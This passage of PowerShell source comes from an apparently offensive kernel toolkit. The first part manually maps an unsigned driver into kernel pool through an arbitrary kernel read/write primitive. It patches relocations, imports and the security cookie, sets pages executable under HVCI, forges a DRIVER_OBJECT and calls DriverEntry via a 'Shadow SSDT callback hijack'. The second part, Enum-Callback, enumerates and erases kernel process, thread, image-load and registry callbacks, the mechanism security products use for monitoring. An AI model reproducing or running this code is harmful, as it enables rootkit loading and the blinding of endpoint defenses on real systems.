            $AllocRVA = Resolve-ExportAddress -DllName ntoskrnl.exe -FunctionName ExAllocatePoolWithTag | select -ExpandProperty RVA
            $AllocVA  = [Int64]($KernelBase + $AllocRVA)
            $PoolBase = Invoke-KernelFunctionAtVa -Handle $handle -FunctionVA $AllocVA -Args @(0L, [Int64]$ImageSize, [Int64]0x4472764D) | select -ExpandProperty ReturnValue
        }

        if ($PoolBase -eq $null -or $PoolBase -eq 0) {
            Log "Pool allocation returned NULL!" 'ERROR'
            throw "Pool allocation returned NULL (shadow space exhausted? reboot & retry)"
        }

        $ExecBase = $PoolBase

        $State.PoolBase = $PoolBase
        Log ("  Pool at 0x{0:X}" -f $PoolBase) 'OK'

        # ==============================================================
        # PHASE 3 -- Relocations on local buffer (0 kernel calls)
        # ==============================================================

        $State.Phase = 'PHASE3_RELOCATIONS'
        $Delta = [Int64]($PoolBase - $OrigBase)
        Log ("PHASE 3: Relocations (delta=0x{0:X})..." -f $Delta)

        $RelocCount = 0
        if ($Delta -ne 0) {
            $RD = $NT.OptionalHeader.DataDirectory[5]
            if ($RD.VirtualAddress -ne 0 -and $RD.Size -ne 0) {
                Log ("  Reloc dir at RVA 0x{0:X}, size 0x{1:X}" -f [Int64]$RD.VirtualAddress, [Int64]$RD.Size)
                $Pos = $RD.VirtualAddress
                $End = $Pos + $RD.Size

                while ($Pos -lt $End) {
                    $BlockRVA  = [Int32][BitConverter]::ToUInt32($Image, $Pos)
                    $BlockSize = [Int32][BitConverter]::ToUInt32($Image, $Pos + 4)
                    if ($BlockSize -eq 0) { break }

                    $Count = ($BlockSize - 8) / 2
                    for ($e = 0; $e -lt $Count; $e++) {
                        $Entry = [BitConverter]::ToUInt16($Image, $Pos + 8 + $e * 2)
                        if (($Entry -shr 12) -eq 10) {
                            $Fix = $BlockRVA + ($Entry -band 0xFFF)
                            $Old = [BitConverter]::ToInt64($Image, $Fix)
                            [Array]::Copy(
                                [BitConverter]::GetBytes([Int64]($Old + $Delta)),
                                0, $Image, $Fix, 8
                            )
                            $RelocCount++
                        }
                    }
                    $Pos += $BlockSize
                }
            }
        }
        $State.RelocCount = $RelocCount
        Log ("  Applied {0} relocations" -f $RelocCount) 'OK'

        # ==============================================================
        # PHASE 3.5 -- Fix /GS Security Cookie (0 kernel calls)
        # ==============================================================

        $State.Phase = 'PHASE3_5_SECURITY_COOKIE'
        Log "PHASE 3.5: Checking /GS security cookie..."

        # IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG is DataDirectory[10]
        $LoadConfigDir = $NT.OptionalHeader.DataDirectory[10]

        if ($LoadConfigDir.VirtualAddress -eq 0 -or $LoadConfigDir.Size -eq 0) {
            Log "  No LoadConfig directory found (skipping cookie fix)"
        } else {
            $LoadConfigRVA = [Int32]$LoadConfigDir.VirtualAddress
            # In 64-bit IMAGE_LOAD_CONFIG_DIRECTORY64, SecurityCookie is at offset 0x58
            $CookieVA = [BitConverter]::ToInt64($Image, $LoadConfigRVA + 0x58)

            if ($CookieVA -eq 0) {
                Log "  SecurityCookie is NULL (skipping cookie fix)"
            } else {
                # Convert relocated kernel VA back to local $Image array offset
                $CookieOffset = [Int32]($CookieVA - $PoolBase)

                if ($CookieOffset -lt 0 -or ($CookieOffset + 8) -gt $ImageSize) {
                    Log ("  Cookie offset 0x{0:X} out of bounds!" -f $CookieOffset) 'ERROR'
                    throw "Invalid SecurityCookie offset"
                }

                $CurrentCookie = [BitConverter]::ToInt64($Image, $CookieOffset)
                $DefaultCookie = 0x00002B992DDFA232L

                if ($CurrentCookie -ne $DefaultCookie) {
                    Log ("  Cookie value 0x{0:X} != default 0x{1:X} (already fixed or custom)" -f $CurrentCookie, $DefaultCookie) 'WARN'
                } else {
                    # Generate non-default entropy cookie
                    $NewCookie = $DefaultCookie -bxor ([Int64]$PID) -bxor ([Int64][DateTime]::UtcNow.Ticks -band 0xFFFFFFFFFFFFL)
                    if ($NewCookie -eq $DefaultCookie -or $NewCookie -eq 0) {
                        $NewCookie = 0x00002B992DDFA233L
                    }

                    [Array]::Copy([BitConverter]::GetBytes($NewCookie), 0, $Image, $CookieOffset, 8)
                    Log ("  Patched SecurityCookie at offset 0x{0:X}: 0x{1:X} -> 0x{2:X}" -f $CookieOffset, $CurrentCookie, $NewCookie) 'OK'
                }
            }
        }

        # ==============================================================
        # PHASE 4 -- Resolve imports + patch IAT locally
        # ==============================================================

        $State.Phase = 'PHASE4_IMPORTS'
        Log "PHASE 4: Resolving imports..."

        $ImportCount = 0
        $UnresolvedCount = 0
        $ID = $NT.OptionalHeader.DataDirectory[1]

        if ($ID.VirtualAddress -ne 0) {
            $DPos = $ID.VirtualAddress

            while ($true) {
                $OFT  = [Int32][BitConverter]::ToUInt32($Image, $DPos + 0)
                $NRVA = [Int32][BitConverter]::ToUInt32($Image, $DPos + 12)
                $FT   = [Int32][BitConverter]::ToUInt32($Image, $DPos + 16)
                if ($NRVA -eq 0) { break }

                $NEnd = [Array]::IndexOf($Image, [byte]0, $NRVA)
                $Dll  = [System.Text.Encoding]::ASCII.GetString($Image, $NRVA, $NEnd - $NRVA)
                Log ("  DLL: {0}" -f $Dll)

                $Thunk = if ($OFT -ne 0) { $OFT } else { $FT }
                $Idx = 0

                while ($true) {
                    $TV = [BitConverter]::ToInt64($Image, $Thunk + $Idx * 8)
                    if ($TV -eq 0) { break }

                    if (($TV -band ([Int64]::MinValue)) -eq 0) {
                        $HintOfs = [Int32]($TV -band 0x7FFFFFFF)
                        $FnEnd   = [Array]::IndexOf($Image, [byte]0, $HintOfs + 2)
                        $FnName  = [System.Text.Encoding]::ASCII.GetString(
                            $Image, $HintOfs + 2, $FnEnd - $HintOfs - 2
                        )

                        $State.LastImport = "{0}!{1}" -f $Dll, $FnName

                        # Resolve from PE export table locally (no SSDT call needed)
                        $Addr = 0
                        try {
                            $SymResult = Resolve-ExportAddress `
                                -DllName $Dll -FunctionName $FnName -ErrorAction SilentlyContinue
                            if ($SymResult -and $SymResult.RVA) {
                                $Addr = [Int64]($KernelBase + [Int64]$SymResult.RVA)
                            }
                        } catch {
                            Log ("    Export lookup failed for {0}!{1}, trying SSDT..." -f $Dll, $FnName) 'WARN'
                        }

                        # Fallback to MmGetSystemRoutineAddress via SSDT
                        if ($Addr -eq 0) {
                            $UPtr = Init-NativeString -Value $FnName -Encoding Unicode
                            try {
                                $AllocRVA = Resolve-ExportAddress -DllName ntoskrnl.exe -FunctionName MmGetSystemRoutineAddress | select -ExpandProperty RVA
                                $AllocVA  = [Int64]($KernelBase + $AllocRVA)
                                $Addr     = Invoke-KernelFunctionAtVa -Handle $handle -FunctionVA $AllocVA -Args @($UPtr, 0L) | select -ExpandProperty ReturnValue
                            } catch {
                                Log ("    SSDT fallback failed for {0}!{1}: {2}" -f $Dll, $FnName, $_.Exception.Message) 'ERROR'
                                $Addr = 0
                            } finally {
                                Release-NativeString -StringPtr $UPtr
                            }
                        }

                        if ($Addr -ne 0) {
                            [Array]::Copy(
                                [BitConverter]::GetBytes([Int64]$Addr),
                                0, $Image, $FT + $Idx * 8, 8
                            )
                            Log ("    {0} = 0x{1:X}" -f $FnName, $Addr)
                            $ImportCount++
                        } else {
                            Log ("    UNRESOLVED: {0}!{1}" -f $Dll, $FnName) 'WARN'
                            $UnresolvedCount++
                        }
                    }
                    $Idx++
                }
                $DPos += 20
            }
        }

        $State.ImportCount = $ImportCount
        Log ("  Resolved {0} imports, {1} unresolved" -f $ImportCount, $UnresolvedCount) $(if ($UnresolvedCount -gt 0) {'WARN'} else {'OK'})

        # ==============================================================
        # PHASE 5 -- Write image to kernel in chunks
        # ==============================================================

        $State.Phase = 'PHASE5_WRITE_IMAGE'
        $TotalChunks = [Math]::Ceiling($ImageSize / $ChunkSize)
        Log ("PHASE 5: Writing 0x{0:X} bytes in {1} chunks..." -f $ImageSize, $TotalChunks)

        $Offset = 0
        $ChunkNum = 0
        while ($Offset -lt $ImageSize) {
            $Len   = [Math]::Min($ChunkSize, $ImageSize - $Offset)
            $Chunk = New-Object byte[] $Len
            [Array]::Copy($Image, $Offset, $Chunk, 0, $Len)

            try {
                Write-KernelVaMemory -Handle $handle -TargetVA ([Int64]($PoolBase + $Offset)) -Bytes $Chunk | Out-Null
            } catch {
                Log ("  CRASH writing chunk {0}/{1} at offset 0x{2:X} (VA 0x{3:X}, Len=0x{4:X}): {5}" -f `
                    $ChunkNum, $TotalChunks, $Offset, [Int64]($PoolBase + $Offset), $Len, $_.Exception.Message) 'ERROR'
                throw
            }

            $ChunkNum++
            $State.ChunksWritten = $ChunkNum
            Log ("  Chunk {0}/{1} OK (0x{2:X} bytes at offset 0x{3:X})" -f $ChunkNum, $TotalChunks, $Len, $Offset)
            $Offset += $Len
        }

        $State.ChunksWritten = $ChunkNum
        Log ("  {0} chunks written" -f $ChunkNum) 'OK'

        # ==============================================================
        # PHASE 5.5 -- Flip pages to executable (Win11/HVCI only)
        # MmSetPageProtection talks to the hypervisor EPT gets X bit
        # ==============================================================

        if ($osBuild -ge 22000) {
            $State.Phase = 'PHASE5_5_SET_PROTECTION'
            Log "PHASE 5.5: MmSetPageProtection PAGE_EXECUTE_READWRITE..."

            $ProtRVA = Resolve-SymbolRva -FunctionName MmSetPageProtection
            $ProtVA  = [Int64]($KernelBase + $ProtRVA)
            Log ("  MmSetPageProtection at 0x{0:X}" -f $ProtVA)

            # MmSetPageProtection(PVOID VA, SIZE_T Size, ULONG NewProtect)
            # PAGE_EXECUTE_READWRITE = 0x40
            $ProtResult = Invoke-KernelFunctionAtVa `
                -Handle $handle `
                -FunctionVA $ProtVA `
                -Args @($PoolBase, [Int64]$ImageSize, [Int64]0x40) | select -ExpandProperty ReturnValue
            Log ("  MmSetPageProtection returned: {0}" -f $ProtResult) $(if ($ProtResult -ne 0) {'OK'} else {'WARN'})
        }

        # ==============================================================
        # PHASE 6 -- Create DRIVER_OBJECT
        # ==============================================================

        $State.Phase = 'PHASE6_DRIVER_OBJECT'
        Log "PHASE 6: Creating DRIVER_OBJECT..."

        $DrvObjSize = 0x1A0

        # 6a: IoDriverObjectType
        $State.Phase = 'PHASE6a_IoDriverObjectType'
        $TypeRVA = [Int64](Resolve-ExportAddress `
            -DllName ntoskrnl.exe -FunctionName IoDriverObjectType |
            Select-Object -ExpandProperty RVA)
        $TypeVA  = [Int64]($KernelBase + $TypeRVA)
        $readRes = Read-KernelVaToUserAlloc -Handle $handle -TargetVA $TypeVA -Size 8
        if (-not $readRes.Status.Success -or $readRes.AllocatedUserPtr -eq [IntPtr]::Zero) {
            throw "Failed to read IoDriverObjectType"
        }
        try {
            $TypePtr = [Int64][Marshal]::ReadInt64($readRes.AllocatedUserPtr, 0)
        } finally {
            Release-IntPtr $readRes.AllocatedUserPtr -Method NtHandle
        }
        Log ("  IoDriverObjectType at 0x{0:X} -> 0x{1:X}" -f $TypeVA, $TypePtr)

        # 6b: ObCreateObject
        $State.Phase = 'PHASE6b_ObCreateObject'
        $NamePtr    = Init-NativeString -Value "\Driver\${DriverName}" -Encoding Unicode
        $ObjAttrPtr = Set-IntPtr -Size 48
        $OutPtr     = Set-IntPtr -Size 8

        $Marshal::WriteInt32($ObjAttrPtr, 0,  48)
        $Marshal::WriteInt64($ObjAttrPtr, 8,  0)
        $Marshal::WriteInt64($ObjAttrPtr, 16, $NamePtr.ToInt64())
        $Marshal::WriteInt32($ObjAttrPtr, 24, 0x42)
        $Marshal::WriteInt64($ObjAttrPtr, 32, 0)
        $Marshal::WriteInt64($ObjAttrPtr, 40, 0)

        Log ("  Calling ObCreateObject (TypeObj=0x{0:X}, Size=0x{1:X})..." -f $TypePtr, $DrvObjSize)

        $AllocRVA = Resolve-ExportAddress -DllName ntoskrnl.exe -FunctionName ObCreateObject | select -ExpandProperty RVA
        $AllocVA  = [Int64]($KernelBase + $AllocRVA)
        $St = Invoke-KernelFunctionAtVa -Handle $handle -FunctionVA $AllocVA -Args @(
            0L, $TypePtr, $ObjAttrPtr.ToInt64(), 0L, 0L,
            [Int64]$DrvObjSize, 0L, 0L, $OutPtr.ToInt64()
        ) | select -ExpandProperty ReturnValue

        $DrvObjVA = $Marshal::ReadInt64($OutPtr)

        if ($DrvObjVA -eq 0) {
            Log ("ObCreateObject FAILED: NTSTATUS=0x{0:X}" -f $St) 'ERROR'
            throw ("ObCreateObject failed: 0x{0:X}" -f $St)
        }

        $State.DrvObjVA = $DrvObjVA
        Log ("  DriverObject at 0x{0:X} (status 0x{1:X})" -f $DrvObjVA, $St) 'OK'

        # 6c: Build + write DRIVER_OBJECT
        $State.Phase = 'PHASE6c_InitDriverObject'

        $IopRVA = [Int64](Resolve-SymbolRva -FunctionName IopInvalidDeviceRequest)
        $IopVA  = [Int64]($KernelBase + $IopRVA)
        Log ("  IopInvalidDeviceRequest = 0x{0:X}" -f $IopVA)

        $DO = New-Object byte[] $DrvObjSize

        $W8 = { param($Off, [Int64]$V)
            [Array]::Copy([BitConverter]::GetBytes($V), 0, $DO, $Off, 8) }
        $W4 = { param($Off, [Int32]$V)
            [Array]::Copy([BitConverter]::GetBytes($V), 0, $DO, $Off, 4) }
        $W2 = { param($Off, [Int16]$V)
            [Array]::Copy([BitConverter]::GetBytes($V), 0, $DO, $Off, 2) }

        & $W2 0x00 ([Int16]4)                                # Type = IO_TYPE_DRIVER
        & $W2 0x02 ([Int16]$DrvObjSize)                      # Size
        & $W8 0x18 ([Int64]$ExecBase)                        # DriverStart = exec VA
        & $W4 0x20 ([Int32]$ImageSize)                       # DriverSize
        & $W8 0x30 ([Int64]($DrvObjVA + 0x150))              # DriverExtension
        & $W8 0x58 ([Int64]($ExecBase + $EntryRVA))          # DriverInit  = exec entry

        for ($m = 0; $m -lt 28; $m++) {
            & $W8 (0x70 + $m * 8) ([Int64]$IopVA)
        }

        & $W8 0x150 ([Int64]$DrvObjVA)                       # Extension.DriverObject = self

        Log "  Writing DRIVER_OBJECT..."
        Write-KernelVaMemory -Handle $handle -TargetVA ([Int64]$DrvObjVA) -Bytes $DO | Out-Null
        Log ("  DRIVER_OBJECT initialized: Start=0x{0:X} Size=0x{1:X} Init=0x{2:X}" -f `
            $PoolBase, $ImageSize, [Int64]($PoolBase + $EntryRVA)) 'OK'

        # 6d: ObInsertObject + ObMakeTemporaryObject
        $State.Phase = 'PHASE6d_ObInsert'
        Log "  ObInsertObject..."
        $AllocRVA = Resolve-ExportAddress -DllName ntoskrnl.exe -FunctionName ObInsertObject | select -ExpandProperty RVA
        $AllocVA  = [Int64]($KernelBase + $AllocRVA)
        $St = Invoke-KernelFunctionAtVa -Handle $handle -FunctionVA $AllocVA `
            -Args @($DrvObjVA, 0L, [Int64]0x1F01FF, 0L, 0L, 0L) | select -ExpandProperty ReturnValue

        Log "  ObMakeTemporaryObject..."
        $AllocRVA = Resolve-ExportAddress -DllName ntoskrnl.exe -FunctionName ObMakeTemporaryObject | select -ExpandProperty RVA
        $AllocVA  = [Int64]($KernelBase + $AllocRVA)
        $St = Invoke-KernelFunctionAtVa -Handle $handle -FunctionVA $AllocVA `
            -Args @($DrvObjVA, 0L) | select -ExpandProperty ReturnValue


        Log "PHASE 6 complete" 'OK'

        # ==============================================================
        # PHASE 7 -- Call DriverEntry via Shadow SSDT callback hijack
        # ==============================================================

        $State.Phase = 'PHASE7_DRIVER_ENTRY'
        $RegPtr  = Init-NativeString -Value $RegistryPath -Encoding Unicode
        $EntryVA = [Int64]($ExecBase + $EntryRVA)
        $State.EntryVA = $EntryVA

        Log ("PHASE 7: Calling DriverEntry at 0x{0:X}..." -f $EntryVA)
        Log ("  Arg1 DriverObject = 0x{0:X}" -f $DrvObjVA)
        Log ("  Arg2 RegistryPath = {0}" -f $RegistryPath)

        # --- Shadow SSDT callback hijack (inline, 2-param) ---
        $Ret = Invoke-KernelFunctionAtVa -Handle $handle -FunctionVA $EntryVA -Args @([Int64]$DrvObjVA, [Int64]$RegPtr.ToInt64()) | select -ExpandProperty ReturnValue
        $StatusText = if ($Ret -eq 0) { 'STATUS_SUCCESS' } else { "0x{0:X}" -f $Ret }
        Log ("DriverEntry returned: {0}" -f $StatusText) $(if ($Ret -eq 0) {'OK'} else {'WARN'})

        # ==============================================================
        # POST-ENTRY -- Clear DO_DEVICE_INITIALIZING on all devices
        # IopLoadDriver does this after DriverEntry returns SUCCESS.
        # Without it the I/O Manager rejects NtCreateFile with
        # STATUS_NO_SUCH_DEVICE (0xC000000E).
        # ==============================================================

        if ($Ret -eq 0) {
            $DevObj   = Read-KernelInt64 ($DrvObjVA + 0x08)
            $DevCount = 0
            while ($DevObj -ne 0) {
                $Flags    = Read-KernelInt32 ($DevObj + 0x30)
                $NewFlags = $Flags -band (-bnot 0x80)
                if ($Flags -ne $NewFlags) {
                    Write-KernelVaMemory -Handle $handle -TargetVA ([Int64]($DevObj + 0x30)) -Bytes ([BitConverter]::GetBytes([Int32]$NewFlags)) | Out-Null
                    $DevCount++
                    Log ("  Cleared DO_DEVICE_INITIALIZING on device 0x{0:X} (flags 0x{1:X} -> 0x{2:X})" -f $DevObj, $Flags, $NewFlags)
                }
                $DevObj = Read-KernelInt64 ($DevObj + 0x10)
            }
            Log ("  {0} device(s) unblocked" -f $DevCount) 'OK'
        }

        Log "============================================"
        Log "MAPPING COMPLETE"
        Log ("  DriverObject = 0x{0:X}" -f $DrvObjVA)
        Log ("  ImageBase    = 0x{0:X}" -f $PoolBase)
        Log ("  ImageSize    = 0x{0:X}" -f $ImageSize)
        Log ("  EntryPoint   = 0x{0:X}" -f $EntryVA)
        Log ("  NtStatus     = {0}" -f $StatusText)
        Log ("  Imports      = {0} resolved" -f $ImportCount)
        Log ("  Relocations  = {0} applied" -f $RelocCount)
        Log ("  Log saved to : {0}" -f $LogPath)
        Log "============================================" 'OK'

        # ==============================================================
        # POST-ENTRY -- Open device handle (inline Get-MappedDriverHandle)
        # ==============================================================

        $DevHandle = [IntPtr]::Zero
        if ($Ret -eq 0 -and $DeviceName) {
            $filePath = "\$DevicePrefix\$DeviceName"
            Log ("  Opening handle to {0}..." -f $filePath)

            $FileHandle       = [IntPtr]::Zero
            $IoStatusBlock    = Set-IntPtr -Size 16
            $ObjectAttributes = Set-IntPtr -Size 48 -WriteSizeAtZero
            $ObjectName       = Init-NativeString -Encoding Unicode -Value $filePath
            $Marshal::WriteIntPtr($ObjectAttributes, 0x10, $ObjectName)
            $Marshal::WriteInt32($ObjectAttributes,  0x18, 0x40)

            $hr = $KHNtApi::NtCreateFile(
                ([ref]$FileHandle),
                0xC0000000,
                $ObjectAttributes,
                $IoStatusBlock,
                [IntPtr]::Zero,
                0x00,
                0x03,
                0x01,
                0x00,
                [IntPtr]::Zero,
                0x00
            )

            Release-IntPtr -handle $IoStatusBlock
            Release-IntPtr -handle $ObjectAttributes
            Release-NativeString -StringPtr $ObjectName

            if ($hr -eq 0) {
                $DevHandle = $FileHandle
                Log ("  Handle = 0x{0:X}" -f $DevHandle.ToInt64()) 'OK'
            } else {
                Log ("  NtCreateFile failed: 0x{0:X8}" -f $hr) 'WARN'
            }
        }

        [PSCustomObject]@{
            DriverObject = $DrvObjVA
            ImageBase    = $PoolBase
            ImageSize    = $ImageSize
            EntryPoint   = $EntryVA
            NtStatus     = $Ret
            Handle       = $DevHandle
        }

    } catch {
        Log "============================================"
        Log "CRASH / EXCEPTION" 'ERROR'
        Log ("  Phase       : {0}" -f $State.Phase) 'ERROR'
        Log ("  Error       : {0}" -f $_.Exception.Message) 'ERROR'
        Log ("  PoolBase    : 0x{0:X}" -f $State.PoolBase) 'ERROR'
        Log ("  DrvObjVA    : 0x{0:X}" -f $State.DrvObjVA) 'ERROR'
        Log ("  ImageSize   : 0x{0:X}" -f $State.ImageSize) 'ERROR'
        Log ("  EntryVA     : 0x{0:X}" -f $State.EntryVA) 'ERROR'
        Log ("  LastImport  : {0}" -f $State.LastImport) 'ERROR'
        Log ("  RelocCount  : {0}" -f $State.RelocCount) 'ERROR'
        Log ("  ImportCount : {0}" -f $State.ImportCount) 'ERROR'
        Log ("  ChunksWritten: {0}" -f $State.ChunksWritten) 'ERROR'
        Log ("  ScriptStack : {0}" -f $_.ScriptStackTrace) 'ERROR'
        Log "============================================"
        Log ("Log saved to: {0}" -f $LogPath) 'ERROR'

        throw
    } finally {
        $Pin.Free()
    }
}
#endregion
#region Callback
function Enum-Callback {
    <#
    .SYNOPSIS
        Enumerates or erases kernel callbacks.
    .DESCRIPTION
        Enum-Callback -Type <type>                       -> list registered callbacks
        Enum-Callback -Type <type> -Erase -Slot <id>     -> erase/disable a specific callback
    .PARAMETER Type
        Process, Thread, ImageLoad, Registry, ObProcess, ObThread, Etw
    .PARAMETER Erase
        Switch to enable removal mode.
    .PARAMETER Slot
        Slot index (array types) or entry index (list types) to erase.
    .EXAMPLE
        Enum-Callback -Type Process
        Enum-Callback -Type Registry -Erase -Slot 1
    #>
    [CmdletBinding()]
    param(

        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)]
        [ValidateSet('Process','Thread','ImageLoad','Registry','ObProcess','ObThread','Etw')]
        [string]$Type,

        [switch]$Erase,
        [switch]$Force,
        [int]$Slot = -1
    )

    if ($Erase -and $Slot -lt 0) {
        Write-Error "Erase requires -Slot <index>."
        return
    }

    # --- Get ntoskrnl base ---
    $ntInfo = Get-KernelModuleInfo -Handle $Handle -ModuleName "ntoskrnl.exe"
    $ntBase = $ntInfo.ImageBase

    # --- Build module list for VA->module resolution ---
    $moduleList = Get-KernelModuleList -Handle $Handle

    # --- Helper: resolve VA to module!symbol+disp ---
    function Resolve-CallbackName {
        param([Int64]$VA)
        if ($VA -eq 0 -or $VA -gt 0) { return "-" }
        $mod = Resolve-VaToModule -VA $VA -Modules $moduleList
        $cbRva = $VA - $ntBase
        if ($cbRva -gt 0 -and $cbRva -lt $ntInfo.ImageSize) {
            $sym = Resolve-SymbolName -Rva $cbRva
            if ($sym -and $sym.Displacement -eq 0) { return "$mod!$($sym.Name)" }
            elseif ($sym) { return "$mod!$($sym.Name)+0x$("{0:X}" -f $sym.Displacement)" }
        }
        return $mod
    }

    # --- Determine which symbols/exports we need ---
    $pdbSymbolMap = @{
        'Process'   = 'PspCreateProcessNotifyRoutine'
        'Thread'    = 'PspCreateThreadNotifyRoutine'
        'ImageLoad' = 'PspLoadImageNotifyRoutine'
        'Registry'  = 'CallbackListHead'
    }

    $isArrayType = $Type -in @('Process','Thread','ImageLoad')
    $isListType  = $Type -eq 'Registry'
    $isObType    = $Type -in @('ObProcess','ObThread')

    # ======================================================================
    # ARRAY TYPES: Process, Thread, ImageLoad
    # ======================================================================
    if ($isArrayType) {
        $symName = $pdbSymbolMap[$Type]
        $rva = Resolve-SymbolRva -FunctionName $symName
        if ($null -eq $rva -or $rva -le 0) {
            Write-Error "PDB symbol '$symName' not found."
            return
        }

        $arrayVA = $ntBase + $rva

        if (-not $Erase) {
            # --- ENUMERATE ---
            $arrayBytes = Read-KernelSafe -Handle $Handle -VA $arrayVA -Size 512
            if ($null -eq $arrayBytes) {
                Write-Error "Failed to read callback array at 0x$("{0:X}" -f $arrayVA)"
                return
            }

            $results = @()
            for ($i = 0; $i -lt 64; $i++) {
                $rawPtr = Get-Int64FromBytes -Bytes $arrayBytes -Offset ($i * 8)
                if ($rawPtr -eq 0) { continue }

                $blockPtr = $rawPtr -band (-16)

                $blockBytes = Read-KernelSafe -Handle $Handle -VA $blockPtr -Size 0x18
                if ($null -eq $blockBytes) {
                    $results += [PSCustomObject]@{
                        Slot     = $i
                        Function = "0x{0:X}" -f 0
                        Module   = "read-failed"
                        Context  = "0x{0:X}" -f 0
                        BlockPtr = "0x{0:X}" -f $blockPtr
                    }
                    continue
                }

                $funcAddr = Get-Int64FromBytes -Bytes $blockBytes -Offset 0x08
                $context  = Get-Int64FromBytes -Bytes $blockBytes -Offset 0x10
                $modName  = Resolve-CallbackName -VA $funcAddr

                $results += [PSCustomObject]@{
                    Slot     = $i
                    Function = "0x{0:X}" -f $funcAddr
                    Module   = $modName
                    Context  = "0x{0:X}" -f $context
                    BlockPtr = "0x{0:X}" -f $blockPtr
                }
            }

            return $results
        }
        else {
            # --- ERASE via exported kernel APIs (Invoke-KernelFunctionAtVa) ---
            if ($Slot -lt 0 -or $Slot -ge 64) {
                Write-Error "Slot must be 0-63."
                return
            }

            $arrayBytes = Read-KernelSafe -Handle $Handle -VA $arrayVA -Size 512
            if ($null -eq $arrayBytes) { Write-Error "Failed to read array."; return }

            $rawPtr = Get-Int64FromBytes -Bytes $arrayBytes -Offset ($Slot * 8)
            if ($rawPtr -eq 0) {
                Write-Warning "Slot $Slot is already empty."
                return
            }

            $blockPtr = $rawPtr -band (-16)
            $blockBytes = Read-KernelSafe -Handle $Handle -VA $blockPtr -Size 0x18
            if ($null -eq $blockBytes) { Write-Error "Failed to read callback block."; return }

            $funcAddr = Get-Int64FromBytes -Bytes $blockBytes -Offset 0x08

            $removeApiMap = @{
                'Process'   = @{ Api = 'PsSetCreateProcessNotifyRoutine';  Args = @($funcAddr, [Int64]1) }
                'Thread'    = @{ Api = 'PsRemoveCreateThreadNotifyRoutine'; Args = @($funcAddr) }
                'ImageLoad' = @{ Api = 'PsRemoveLoadImageNotifyRoutine';    Args = @($funcAddr) }
            }

            $apiInfo   = $removeApiMap[$Type]
            $apiExport = Resolve-ExportAddress -DllName "ntoskrnl.exe" -FunctionName $apiInfo.Api
            if ($null -eq $apiExport) {
                Write-Error "Export $($apiInfo.Api) not found."
                return
            }

            $apiVA = $ntBase + $apiExport.RVA
            $modName = Resolve-CallbackName -VA $funcAddr

            Write-Host "[*] Calling $($apiInfo.Api) to remove slot $Slot ($modName @ 0x$("{0:X}" -f $funcAddr))..." -ForegroundColor Yellow
            $callResult = Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $apiVA -Args $apiInfo.Args

            if ($callResult.ReturnValue -eq 0) {
                Write-Host "[+] $Type callback slot $Slot removed via $($apiInfo.Api). NTSTATUS=0x$("{0:X}" -f $callResult.ReturnValue)" -ForegroundColor Green
            } elseif ($Force.IsPresent) {
                Write-Warning "$($apiInfo.Api) returned NTSTATUS=0x$("{0:X}" -f $callResult.ReturnValue) - -Force specified, nullifying slot $Slot."

                $slotVA    = $arrayVA + ($Slot * 8)
                $zeroBytes = [byte[]]::new(8)
                Write-KernelVaMemory -Handle $Handle -TargetVA $slotVA -Bytes $zeroBytes
                Write-Host "[+] Slot $Slot nullified at 0x$("{0:X}" -f $slotVA)." -ForegroundColor Yellow
            } else {
                Write-Warning "$($apiInfo.Api) returned NTSTATUS=0x$("{0:X}" -f $callResult.ReturnValue). Use -Force to nullify the slot directly."
            }
        }
    }

    # ======================================================================
    # REGISTRY CALLBACKS (linked list)
    # ======================================================================
    elseif ($isListType) {
        $symName = $pdbSymbolMap[$Type]
        $rva = Resolve-SymbolRva -FunctionName $symName
        if ($null -eq $rva -or $rva -le 0) {
            Write-Error "PDB symbol '$symName' not found."
            return
        }

        $listHeadVA = $ntBase + $rva

        $headBytes = Read-KernelSafe -Handle $Handle -VA $listHeadVA -Size 16
        if ($null -eq $headBytes) {
            Write-Error "Failed to read CallbackListHead."
            return
        }

        $flink = Get-Int64FromBytes -Bytes $headBytes -Offset 0

        if (-not $Erase) {
            # --- ENUMERATE ---
            $results = @()
            $current = $flink
            $idx     = 0

            while ($current -ne $listHeadVA -and $current -ne 0 -and $idx -lt 64) {
                $entryBytes = Read-KernelSafe -Handle $Handle -VA $current -Size 0x30
                if ($null -eq $entryBytes) { break }

                $nextFlink = Get-Int64FromBytes -Bytes $entryBytes -Offset 0x00
                $cookie    = Get-Int64FromBytes -Bytes $entryBytes -Offset 0x18
                $funcAddr  = Get-Int64FromBytes -Bytes $entryBytes -Offset 0x28
                $modName   = Resolve-CallbackName -VA $funcAddr

                $results += [PSCustomObject]@{
                    Slot      = $idx
                    Function  = "0x{0:X}" -f $funcAddr
                    Module    = $modName
                    Cookie    = "0x{0:X}" -f $cookie
                    EntryAddr = "0x{0:X}" -f $current
                }

                $current = $nextFlink
                $idx++
            }

            return $results

        } else {
            # --- ERASE via CmUnRegisterCallback(Cookie) ---
            $current = $flink
            $idx     = 0

            while ($current -ne $listHeadVA -and $current -ne 0 -and $idx -lt 64) {
                $entryBytes = Read-KernelSafe -Handle $Handle -VA $current -Size 0x30
                if ($null -eq $entryBytes) { break }

                if ($idx -eq $Slot) {
                    $cookie   = Get-Int64FromBytes -Bytes $entryBytes -Offset 0x18
                    $funcAddr = Get-Int64FromBytes -Bytes $entryBytes -Offset 0x28
                    $modName  = Resolve-CallbackName -VA $funcAddr

                    $apiExport = Resolve-ExportAddress -DllName "ntoskrnl.exe" -FunctionName "CmUnRegisterCallback"
                    if ($null -eq $apiExport) {
                        Write-Error "Export CmUnRegisterCallback not found."
                        return
                    }

                    $apiVA = $ntBase + $apiExport.RVA

                    Write-Host "[*] Calling CmUnRegisterCallback(Cookie=0x$("{0:X}" -f $cookie)) for entry $Slot ($modName)..." -ForegroundColor Yellow
                    $callResult = Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $apiVA -Args @($cookie)

                    if ($callResult.ReturnValue -eq 0) {
                        Write-Host "[+] Registry callback entry $Slot removed via CmUnRegisterCallback. NTSTATUS=0x$("{0:X}" -f $callResult.ReturnValue)" -ForegroundColor Green
                    } else {
                        Write-Warning "CmUnRegisterCallback returned NTSTATUS=0x$("{0:X}" -f $callResult.ReturnValue)"
                    }
                    return
                }

                $current = Get-Int64FromBytes -Bytes $entryBytes -Offset 0x00
                $idx++
            }

            Write-Warning "Slot $Slot not found (only $idx entries in list)."
        }
    }

    # ======================================================================
    # OBJECT CALLBACKS: ObProcess / ObThread
    # ======================================================================
    elseif ($isObType) {
